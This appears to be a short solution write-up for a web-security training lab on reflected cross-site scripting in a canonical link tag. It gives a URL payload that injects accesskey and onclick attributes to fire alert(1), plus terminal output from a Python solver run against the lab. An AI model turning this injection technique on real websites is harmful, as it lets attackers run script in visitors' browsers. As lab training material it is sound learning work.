# Lab: Reflected XSS in canonical link tag

### Instructions

 This lab reflects user input in a canonical link tag and escapes angle brackets.

To solve the lab, perform a cross-site scripting attack on the home page that injects an attribute that calls the alert function.

To assist with your exploit, you can assume that the simulated user will press the following key combinations:

- `ALT+SHIFT+X`
- `CTRL+ALT+X`
- `Alt+X`

Please note that the intended solution to this lab is only possible in Chrome. 

### Solution

Because we know the simulated user will be pushing the `x` key, we can set an access key for the page, which will trigger our `alert()` when the key is pressed.

```
/?%27accesskey=%27x%27onclick=%27alert(1)
```

We can hit enter and in a few seconds the simulated user click the key and the alert is triggered, which solves the lab.

### Python Solution

See `xss_17.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_17_reflected_xss_in_canonical_link_tag]
└─$ python xss_17.py https://0acc00cb035832198023945900ea00ca.web-security-academy.net/   
[*] Performing XSS to trigger an alert
[+] Payload is: /?'accesskey='x'onclick='alert(1)
[+] Lab solved!
```